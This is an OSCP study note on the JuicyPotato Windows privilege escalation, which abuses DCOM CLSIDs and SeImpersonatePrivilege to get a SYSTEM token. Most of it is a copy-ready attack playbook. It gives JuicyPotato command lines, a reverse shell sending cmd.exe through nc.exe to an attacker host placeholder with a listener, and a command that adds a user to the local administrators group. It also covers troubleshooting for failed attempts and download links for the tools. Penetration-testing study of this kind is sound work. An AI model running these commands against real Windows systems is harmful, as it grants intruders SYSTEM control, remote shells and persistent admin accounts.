---
tags: [oscp, privesc, windows, potato, juicypotato]
aliases: [JuicyPotato, JuicyPotatoNG, CLSID]
---

# :LiCupSoda: JuicyPotato

Back to [[00 - Which Potato to Use]]

> [!warning] Older boxes only
> JuicyPotato is **patched** on Server 2019 / Win10 1809+ (the OXID resolver was fixed). Use it on **Windows 7–10 ≤ 1809 and Server 2008–2016**. On newer builds use [[RoguePotato]], [[GodPotato]], or [[PrintSpoofer]].

## When to use
- `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` Enabled.
- Older target (build ≤ 17763 is the line; ≤ 2016 safe).
- You can find a working **CLSID** for that OS.

## Mechanism (one line)
Local variant of RottenPotato: abuses DCOM (a chosen CLSID, often BITS) + the OXID resolver on `127.0.0.1:135` to capture and impersonate a SYSTEM token.

## :LiDownload: What to download
- `JuicyPotato.exe` (x64)
- The **CLSID list** for the exact Windows version (critical — see below)
- *(Newer fork)* **JuicyPotatoNG** — revives the technique on some newer builds

## :LiKey: The CLSID — the part that trips people up
A CLSID identifies the DCOM object JuicyPotato hijacks. **Different OS versions need different CLSIDs**, and not all run as SYSTEM.

1. Identify OS: `systeminfo | findstr /B /C:"OS Name"`
2. Open the CLSID list for that OS (References) and pick ones with `NT AUTHORITY\SYSTEM`.
3. Try them until one works.

## :LiListOrdered: Step-by-step

### 1. Pick a port and CLSID, test
```cmd
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami > C:\Windows\Temp\o.txt" -t * -c "{CLSID}"

type C:\Windows\Temp\o.txt
```
Flags:
- `-l 1337` → COM listening port (any free port)
- `-p` → program to launch (`cmd.exe`)
- `-a` → argument to `-p`
- `-t *` → try both `CreateProcessWithToken` (SeImpersonate) **and** `CreateProcessAsUser` (SeAssignPrimaryToken)
- `-c` → the CLSID

### 2. Reverse shell
On Kali `nc -lvnp 443`:
```cmd
JuicyPotato.exe -l 1337 -p c:\windows\temp\nc.exe -a "<KALI> 443 -e cmd.exe" -t * -c "{CLSID}"
```

### 3. Or run a .bat / add admin
```cmd
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c net localgroup administrators user /add" -t * -c "{CLSID}"
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `COM -> recv failed with error: 10038` / `0x6d`
> The chosen **CLSID doesn't work** on this OS. Try a different CLSID from the list for your exact version. Loop through several.

> [!bug] `[-] CreateProcessWithTokenW ... 1314` (A required privilege is not held)
> You only have `SeAssignPrimaryToken`, not `SeImpersonate`. Keep `-t *` (or use `-t u`) so it tries `CreateProcessAsUser`.

> [!bug] Every CLSID fails, box is Server 2019 / Win10 1809+
> JuicyPotato is **patched** here. Switch to [[RoguePotato]] (needs :135 redirector), [[GodPotato]], or [[PrintSpoofer]].

> [!bug] `-l` port already in use
> Change `-l` to another free port (e.g. `-l 9999`).

> [!bug] Nothing happens, no output file
> Try `-t t` (token) or `-t u` (user) explicitly instead of `*`. Confirm the `-p` path exists and `-a` quoting is correct.

## :LiRefreshCw: Fallbacks
Patched box → [[RoguePotato]] / [[GodPotato]] / [[PrintSpoofer]]. Try **JuicyPotatoNG** before giving up on the DCOM approach.

## :LiLibrary: References
- JuicyPotato (ohpe): `https://github.com/ohpe/juicy-potato`
- CLSID lists by OS: `https://github.com/ohpe/juicy-potato/tree/master/CLSID`
- JuicyPotatoNG (antonioCoco): `https://github.com/antonioCoco/JuicyPotatoNG`
- Precompiled mirror: `https://github.com/k4sth4/Juicy-Potato`
